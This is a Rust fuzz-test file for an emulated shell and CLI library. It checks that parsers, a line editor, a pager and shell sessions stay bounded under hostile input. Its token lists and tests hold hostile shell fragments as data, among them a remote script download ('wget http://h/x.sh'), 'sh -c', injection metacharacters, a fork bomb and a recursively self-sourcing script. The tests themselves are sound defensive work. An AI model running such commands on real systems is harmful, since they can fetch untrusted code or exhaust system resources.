//! Hostile input: arbitrary bytes never panic, and output and time stay bounded.

mod common;

use std::time::Duration;

use common::*;
use proptest::prelude::*;
use rsh_clishell::cmd;
use rsh_clishell::shell::builtins::{apply_mode, parse_opts};
use rsh_clishell::shell::syntax::{self, ParseLimits};
use rsh_clishell::shell::{VPath, fnmatch, net, printf, text};
use rsh_clishell::term::{LineEditor, NoAssist, Pager};
use rsh_clishell::{Limits, SessionOptions, ShellSession};

/// Bytes biased towards what matters to the parsers: shell metacharacters, keywords,
/// escape sequences, control keys and line ends.
fn hostile() -> impl Strategy<Value = Vec<u8>> {
    let token = prop_oneof![
        any::<u8>().prop_map(|b| vec![b]),
        Just(b"\r".to_vec()),
        Just(b"\n".to_vec()),
        Just(b"\t".to_vec()),
        Just(b"?".to_vec()),
        Just(b"\x1b[A".to_vec()),
        Just(b"\x1b[D".to_vec()),
        Just(b"\x7f".to_vec()),
        Just(b"\x03".to_vec()),
        Just(b"\x1a".to_vec()),
        Just(b" | ".to_vec()),
        Just(b"$(".to_vec()),
        Just(b"`".to_vec()),
        Just(b"'".to_vec()),
        Just(b"\"".to_vec()),
        Just(b"*".to_vec()),
        Just(b"../".to_vec()),
        Just(b" > /tmp/x".to_vec()),
        Just(b"&&".to_vec()),
        Just(b";".to_vec()),
        Just(b"show ".to_vec()),
        Just(b"conf t\r".to_vec()),
        Just(b"enable\rs3cret\r".to_vec()),
        Just(b"echo ".to_vec()),
        Just(b"ls -la ".to_vec()),
        Just(b"cat ".to_vec()),
        Just(b"wget http://h/x.sh".to_vec()),
        Just(b"sh -c ".to_vec()),
        Just(b"printf %s%d%*c ".to_vec()),
        Just(b"grep -E (a*)*b ".to_vec()),
    ];
    prop::collection::vec(token, 0..120).prop_map(|v| v.concat())
}

fn small_limits() -> Limits {
    Limits {
        max_output_bytes: 64 * 1024,
        max_commands_per_session: 40,
        max_script_commands: 200,
        ..Limits::default()
    }
}

fn opts(pty: bool) -> SessionOptions {
    if pty {
        common::pty()
    } else {
        common::line_mode()
    }
}

fn bound(input: &[u8], limits: &Limits) -> usize {
    let per_command = limits.max_output_bytes + 16 * 1024;
    (limits.max_commands_per_session as usize + 2) * per_command + input.len() * 64
}

fn run_session(mut s: ShellSession, input: Vec<u8>) -> (usize, u64) {
    let rt = tokio::runtime::Builder::new_current_thread()
        .enable_all()
        .build()
        .expect("runtime");
    rt.block_on(async move {
        let mut out = Vec::new();
        let r =
            tokio::time::timeout(Duration::from_secs(20), s.run(input.as_slice(), &mut out)).await;
        let sum = r.expect("session finished in bounded time");
        (out.len(), sum.commands)
    })
}

proptest! {
    #![proptest_config(ProptestConfig { cases: 256, .. ProptestConfig::default() })]

    #[test]
    fn line_editor_never_panics(input in hostile(), max_line in 1usize..64) {
        let spec = netos().dialect.terminal.clone();
        let mut ed = LineEditor::new(&spec, max_line, 8);
        ed.begin(b"p>");
        let mut out = Vec::new();
        for b in &input {
            if ed.feed(*b, &NoAssist, &mut out).is_some() {
                ed.begin(b"p>");
            }
            prop_assert!(ed.buffer().len() <= max_line);
            prop_assert!(ed.cursor() <= ed.buffer().len());
        }
        prop_assert!(out.len() <= input.len() * 4 * (max_line + 8) + 64);
    }

    #[test]
    fn pager_never_panics(text in prop::collection::vec(any::<u8>(), 0..2000), keys in prop::collection::vec(any::<u8>(), 0..50), rows in 0u16..50, cols in 0u16..200) {
        let spec = netos().dialect.terminal.pager.clone().expect("pager");
        let mut p = Pager::new(&spec, b"\r\n", &text, rows, cols);
        let mut out = Vec::new();
        p.start(&mut out);
        for k in keys {
            p.key(k, &mut out);
        }
        prop_assert!(out.len() <= text.len() * 2 + 50 * 64 + 64);
    }

    #[test]
    fn shell_parser_never_panics(input in hostile()) {
        let _ = syntax::parse(&input, ParseLimits { max_tokens: 512, max_commands: 64 });
    }

    #[test]
    fn helpers_never_panic(a in hostile(), b in hostile(), s in "\\PC{0,40}") {
        let args: Vec<Vec<u8>> = b.split(|c| *c == b' ').map(<[u8]>::to_vec).collect();
        prop_assert!(printf::printf(&a, &args, 4096).len() <= 4096 + 4096 * 2);
        let _ = printf::echo_escapes(&a, true);
        let _ = text::tr(&a, &text::tr_set(&b), Some(&text::tr_set(s.as_bytes())), false);
        if let Some(list) = text::parse_list(&s) {
            let _ = text::cut(&a, &list, Some(b':'));
        }
        if let Some(p) = text::parse_awk_print(&s) {
            let _ = text::awk_print(&a, &p, None);
        }
        if let Ok(re) = text::matcher(&s, false, false, true, true) {
            let _ = text::grep(&a, &re, text::GrepOpts::default(), None);
        }
        let _ = text::sort(&a, text::SortOpts { numeric: true, ..Default::default() });
        let _ = apply_mode(&s, 0o644, 0o022, false);
        let _ = net::parse_url(&s, "http");
        let words: Vec<String> = s.split(' ').map(str::to_owned).collect();
        let _ = net::parse_wget(&words);
        let _ = net::parse_curl(&words);
        let _ = net::parse_tftp(&words);
        let _ = parse_opts(&words, "abc", "b", &[("long", 'a')]);
        let active = vec![true; a.len()];
        let _ = fnmatch(&a, &active, &b);
    }

    #[test]
    fn paths_stay_normalised(input in "[./a-z]{0,80}") {
        if let Ok(p) = VPath::resolve(&VPath::parse("/tmp/x").expect("path"), &input, 16, 8) {
            prop_assert!(p.components().len() <= 16);
            prop_assert!(p.components().iter().all(|c| !c.is_empty() && c != "." && c != ".."));
            prop_assert!(p.to_string().starts_with('/'));
        }
    }
}

proptest! {
    #![proptest_config(ProptestConfig { cases: 128, .. ProptestConfig::default() })]

    #[test]
    fn cli_sessions_survive_arbitrary_input(input in hostile(), pty in any::<bool>()) {
        let (h, _) = hooks();
        let mut p = params(h);
        p.limits = small_limits();
        let limits = p.limits.clone();
        let s = ShellSession::cli(netos(), netos_persona(), "admin", p, opts(pty));
        let (n, commands) = run_session(s, input.clone());
        prop_assert!(commands <= limits.max_commands_per_session);
        prop_assert!(n <= bound(&input, &limits));
    }

    #[test]
    fn shell_sessions_survive_arbitrary_input(input in hostile(), pty in any::<bool>(), root in any::<bool>()) {
        let (h, _) = hooks();
        let mut p = params(h);
        p.limits = small_limits();
        let limits = p.limits.clone();
        let login = if root { "root" } else { "admin" };
        let s = ShellSession::shell(busybox(), shell_persona(login), Box::new(fs()), p, opts(pty)).expect("session");
        let (n, commands) = run_session(s, input.clone());
        prop_assert!(commands <= limits.max_commands_per_session);
        prop_assert!(n <= bound(&input, &limits));
    }
}

#[test]
fn runaway_scripts_are_cut_by_the_command_budget() {
    // A script that sources itself recursively and a fork-bomb-shaped line.
    let (h, _) = hooks();
    let s = shell_session(h, line_mode(), "root");
    let input =
        b"echo '. /tmp/r; . /tmp/r' > /tmp/r; . /tmp/r\nf=x; $f$f$f$f\n:(){ :|:& };:\necho alive\n"
            .to_vec();
    let rt = tokio::runtime::Builder::new_current_thread()
        .enable_all()
        .build()
        .expect("rt");
    let out = rt.block_on(async move {
        let mut s = s;
        let mut out = Vec::new();
        tokio::time::timeout(Duration::from_secs(10), s.run(input.as_slice(), &mut out))
            .await
            .expect("bounded");
        out
    });
    assert!(show(&out).ends_with("alive\n"), "{}", show(&out));
}

#[test]
fn huge_globs_and_substitutions_are_bounded() {
    let (h, _) = hooks();
    let s = shell_session(h, line_mode(), "root");
    let nested = format!("echo {}x{}\n", "$(echo ".repeat(40), ")".repeat(40));
    let input = format!("echo /*/*/*/* /*/* * * * * * * * *\n{nested}echo end\n").into_bytes();
    let (n, _) = run_session(s, input);
    assert!(n < 1 << 20);
}

/// Token soup from the shell language: every construct, unbalanced and nested at will.
fn hostile_language() -> impl Strategy<Value = Vec<u8>> {
    const TOKENS: &[&str] = &[
        "[[",
        "]]",
        "((",
        "))",
        "<(",
        ">(",
        "$(",
        "${",
        "}",
        "(",
        ")",
        "{",
        "=(",
        "+=(",
        "[",
        "]",
        "]=",
        "a",
        "a[",
        "${a[",
        "${#a[",
        "${!a[",
        "@]}",
        "*",
        "?",
        " ",
        " ",
        " ",
        "\n",
        ";",
        ";;",
        ";&",
        "&",
        "&&",
        "||",
        "|",
        "<",
        ">",
        ">>",
        "<<E\n",
        "\nE\n",
        "<<<",
        "2>&1",
        "=",
        "==",
        "=~",
        "!=",
        "-v",
        "-z",
        "-eq",
        "!",
        "'",
        "\"",
        "`",
        "\\",
        "$",
        "#",
        "~",
        ",",
        "..",
        ":",
        "%",
        "/",
        "^",
        "if ",
        "then ",
        "fi",
        "for ",
        "in ",
        "do ",
        "done",
        "while ",
        "case ",
        "esac",
        "f() ",
        "function ",
        "declare -A ",
        "local ",
        "export ",
        "unset ",
        "read ",
        "-r ",
        "-a ",
        "trap ",
        "EXIT",
        "INT",
        "ERR",
        "kill ",
        "$$",
        "%1",
        "exec ",
        "eval ",
        "set -eux",
        "IFS=",
        "echo ",
        "cat ",
        "sleep 1",
        "fg",
        "bg",
        "jobs",
        "wait",
        "printf ",
        "stat -c ",
        "%10n",
        "sh -c ",
        ". ",
        "1",
        "0",
        "x",
    ];
    let token = prop_oneof![
        8 => prop::sample::select(TOKENS).prop_map(|t| t.as_bytes().to_vec()),
        1 => any::<u8>().prop_map(|b| vec![b]),
    ];
    prop::collection::vec(token, 0..80).prop_map(|v| v.concat())
}

proptest! {
    #![proptest_config(ProptestConfig { cases: 2048, .. ProptestConfig::default() })]

    #[test]
    fn extended_parser_never_panics(input in hostile_language(), depth in 0usize..24) {
        let options = syntax::ParseOptions {
            grammar: bash_like().dialect.grammar,
            max_depth: depth,
        };
        let _ = syntax::parse_with(&input, ParseLimits { max_tokens: 512, max_commands: 64 }, &options);
        let _ = syntax::parse_report(&input, ParseLimits { max_tokens: 512, max_commands: 64 }, &options);
    }
}

proptest! {
    #![proptest_config(ProptestConfig { cases: 512, .. ProptestConfig::default() })]

    #[test]
    fn extended_shell_survives_arbitrary_scripts(input in hostile_language()) {
        let (h, _) = hooks();
        let mut p = params(h);
        p.limits = small_limits();
        let limits = p.limits.clone();
        let s = ShellSession::shell(bash_like(), shell_persona("root"), Box::new(fs()), p, opts(false)).expect("session");
        let (n, commands) = run_session(s, input.clone());
        prop_assert!(commands <= limits.max_commands_per_session);
        prop_assert!(n <= bound(&input, &limits));
    }
}

/// Text biased towards what matters to the `cmd` parser and built-ins.
fn hostile_cmd() -> impl Strategy<Value = Vec<u8>> {
    const TOKENS: &[&str] = &[
        "&",
        "&&",
        "||",
        "|",
        "(",
        ")",
        "<",
        ">",
        ">>",
        "2>",
        "2>&1",
        "1>&2",
        "^",
        "\"",
        "'",
        "`",
        "%",
        "%%",
        "!",
        "~",
        ":",
        "=",
        "==",
        "/",
        "\\",
        "*",
        "?",
        ".",
        "..\\",
        ",",
        ";",
        " ",
        " ",
        " ",
        "\r",
        "\r",
        "\x03",
        "C:",
        "D:",
        "nul",
        "con",
        "if ",
        "not ",
        "/i ",
        "exist ",
        "defined ",
        "errorlevel ",
        "equ ",
        "gtr ",
        "else ",
        "for ",
        "in ",
        "do ",
        "/f ",
        "/r ",
        "/l ",
        "/d ",
        "\"tokens=1* delims=, skip=1\" ",
        "usebackq ",
        "%i",
        "%%a",
        "%~i",
        "(1,1,5)",
        "echo ",
        "set ",
        "set /a ",
        "set /p ",
        "x",
        "x=",
        "cmd /c ",
        "cmd /v:on /c ",
        "dir ",
        "/s ",
        "/b ",
        "type ",
        "copy ",
        "del ",
        "/q ",
        "md ",
        "more ",
        "findstr ",
        "/r ",
        "/c:",
        "where ",
        "cd ",
        "exit ",
        "/b ",
        "net user ",
        "whoami",
        "ping 127.0.0.1",
        "%CD:~0,-99%",
        "%PATH:;=%",
        "!x:*a=b!",
        "0x",
        "08",
        "2147483647",
        "<<",
        ">>=",
        "+=",
        "/=",
        "-",
        "+",
        "1",
        "0",
        "a",
        "goto ",
        "call ",
        ":label",
    ];
    let token = prop_oneof![
        8 => prop::sample::select(TOKENS).prop_map(|t| t.as_bytes().to_vec()),
        1 => any::<u8>().prop_map(|b| vec![b]),
    ];
    prop::collection::vec(token, 0..80).prop_map(|v| v.concat())
}

proptest! {
    #![proptest_config(ProptestConfig { cases: 2048, .. ProptestConfig::default() })]

    #[test]
    fn cmd_parser_never_panics(input in hostile_cmd(), depth in 0usize..24, max in 0usize..256) {
        let text = String::from_utf8_lossy(&input).into_owned();
        let lookup = |n: &str| n.len().is_multiple_of(2).then(|| format!("é{n}é"));
        for delim in ['%', '!'] {
            let out = cmd::parse::expand(&text, delim, &lookup, max);
            prop_assert!(out.len() <= max);
        }
        let _ = cmd::parse::parse(&text, depth, 64);
        let _ = cmd::parse::split_args(&text, depth % 2 == 0);
        let _ = cmd::parse::split_name(&text, &|n| n.eq_ignore_ascii_case("echo"));
    }
}

proptest! {
    #![proptest_config(ProptestConfig { cases: 512, .. ProptestConfig::default() })]

    #[test]
    fn cmd_sessions_survive_arbitrary_input(input in hostile_cmd(), pty in any::<bool>()) {
        let (h, _) = hooks();
        let mut p = params(h);
        p.limits = small_limits();
        let limits = p.limits.clone();
        let dialect = cmd::CmdDialect::from_yaml(&fixture("illustrative-cmd.yaml"))
            .expect("parse cmd")
            .compile(limits.template_fuel)
            .expect("compile cmd");
        let persona = cmd::CmdPersona {
            facts: serde_json::json!({"hostname": "web01", "domain": "CORP", "users": []}),
            user: "websvc".into(),
            cwd: r"C:\inetpub\wwwroot".into(),
            uid: 1000,
            gid: 1000,
        };
        let spec: rsh_clishell::shell::FsSpec =
            serde_yaml_ng::from_str(&fixture("illustrative-windows-fs.yaml")).expect("fs spec");
        let files = rsh_clishell::shell::MemFs::from_spec(&spec, 8 << 20, 2_000).expect("fs");
        let s = ShellSession::cmd(dialect, persona, Box::new(files), p, opts(pty)).expect("session");
        let (n, commands) = run_session(s, input.clone());
        prop_assert!(commands <= limits.max_commands_per_session);
        prop_assert!(n <= bound(&input, &limits));
    }
}
